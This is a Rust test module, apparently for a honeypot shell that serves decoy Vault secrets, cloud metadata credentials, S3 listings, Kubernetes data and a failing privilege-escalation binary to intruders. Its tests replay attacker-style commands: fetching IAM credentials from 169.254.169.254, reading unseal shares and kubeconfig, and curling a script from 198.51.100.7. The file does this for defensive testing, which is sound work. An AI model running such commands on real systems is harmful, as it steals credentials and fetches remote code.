            let (mut far, _) = super::tests::shell("root", &host.name);
            shares.push(
                far.run_line("cat /root/.vault/unseal-share")
                    .text
                    .trim()
                    .to_string(),
            );
        }
        assert!(
            shell
                .run_line("vault operator unseal wrong")
                .text
                .contains("must be a valid")
        );
        let first = shell
            .run_line(&format!("vault operator unseal {}", shares[0]))
            .text;
        assert!(first.contains("Unseal Progress    1/3"), "{first}");
        shell.run_line(&format!("vault operator unseal {}", shares[1]));
        let open = shell
            .run_line(&format!("vault operator unseal {}", shares[2]))
            .text;
        assert!(open.contains("Sealed             false"), "{open}");
        let secret = shell.run_line("vault kv get secret/prod/db").text;
        assert!(
            secret.contains("password") && secret.contains("seal again"),
            "{secret}"
        );
        // The API over curl sees the same vault.
        let api = shell
            .run_line("curl -s http://vault01:8200/v1/sys/seal-status")
            .text;
        assert!(api.contains("\"sealed\":false"), "{api}");
        shell.run_line("vault operator seal");
        assert!(
            shell
                .run_line("vault status")
                .text
                .contains("Sealed             true")
        );
    }

    #[test]
    fn exploits_compile_and_then_fail_differently_each_time() {
        let (mut shell, _) = shell("www-data", "web01");
        assert!(shell.run_line("pkexec --version").text.contains("0.105"));
        assert!(shell.run_line("sudo -V").text.contains("1.8.31"));
        assert!(shell.run_line("gcc").text.contains("no input files"));
        assert!(
            shell
                .run_line("gcc missing.c -o x")
                .text
                .contains("No such file")
        );
        shell.run_line("cd /tmp");
        shell.run_line("echo 'int main(){}' > pwn.c");
        let built = shell.run_line("gcc pwn.c -o pwn");
        assert_eq!(built.status, 0, "{}", built.text);
        let first = shell.run_line("./pwn");
        let second = shell.run_line("./pwn");
        assert!(first.text.contains("starting race"), "{}", first.text);
        assert_ne!(first.status, 0);
        assert_ne!(first.text, second.text);
        assert!(!shell.run_line("id").text.contains("uid=0"));
        // make builds the same way; nothing waits when the pace is zero.
        assert_eq!(shell.run_line("make pwn").status, 0);
        assert!(shell.take_delay().is_zero());
    }

    #[test]
    fn metadata_credentials_and_listings_never_run_out() {
        let (mut shell, decoys) = shell("root", "web01");
        let role = shell
            .run_line("curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/")
            .text;
        assert_eq!(role, "web01-instance-role");
        let credentials = shell
            .run_line(&format!(
                "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/{role}"
            ))
            .text;
        assert!(
            credentials.contains(&decoys.cloud_credentials().0),
            "{credentials}"
        );
        let saved = shell
            .run_line("wget http://169.254.169.254/latest/meta-data/instance-id")
            .text;
        assert!(saved.contains("saved"), "{saved}");
        assert!(shell.run_line("cat instance-id").text.starts_with("i-0"));
        let page = shell
            .run_line("aws s3api list-objects-v2 --bucket corp-backups")
            .text;
        let page: Value = serde_json::from_str(&page).unwrap();
        assert_eq!(page["Contents"].as_array().unwrap().len(), 100);
        let token = page["NextToken"].as_str().unwrap().to_string();
        let next = shell
            .run_line(&format!(
                "aws s3api list-objects-v2 --bucket corp-backups --starting-token {token}"
            ))
            .text;
        let next: Value = serde_json::from_str(&next).unwrap();
        assert_ne!(next["NextToken"], page["NextToken"]);
        assert_ne!(next["Contents"][0]["Key"], page["Contents"][0]["Key"]);
        let pods = shell.run_line("kubectl get pods -A");
        assert_eq!(pods.text.lines().count(), 401);
        assert!(pods.text.contains("Timeout"));
        assert!(shell.run_line("kubectl get ns").text.contains("Active"));
        assert!(
            shell
                .run_line("cat /root/.kube/config")
                .text
                .contains(":6443")
        );
        // The local model answers at length.
        let answer = shell.run_line("curl -s http://localhost:11434/api/generate -d '{\"prompt\":\"how do I get root\"}'").text;
        assert!(
            answer.contains("\"done\":true") && answer.len() > 600,
            "{answer}"
        );
        // Other addresses are still the downloader's.
        assert!(
            !shell
                .run_line("curl http://198.51.100.7/x.sh")
                .text
                .contains("Ollama")
        );
    }

    #[test]
    fn nothing_changes_for_a_sensor_without_the_decoy() {
        let decoys = Arc::new(Decoys::new(
            "web01",
            &["git".to_string()],
            8,
            Duration::ZERO,
            None,
        ));
        let extras = ShellExtras {
            decoys: Some(decoys),
            ..Default::default()
        };
        let mut shell =
            Shell::new_with_web_server("root", "web01", WebServer::Nginx).with_extras(extras);
        assert!(
            shell
                .run_line("vault status")
                .text
                .contains("command not found")
        );
        assert!(
            shell
                .run_line("kubectl get pods")
                .text
                .contains("command not found")
        );
        assert!(shell.run_line("sudo -V").text.contains("1.9.15"));
        assert!(
            shell
                .run_line("cat /opt/assistant/.env")
                .text
                .contains("No such file")
        );
    }
}
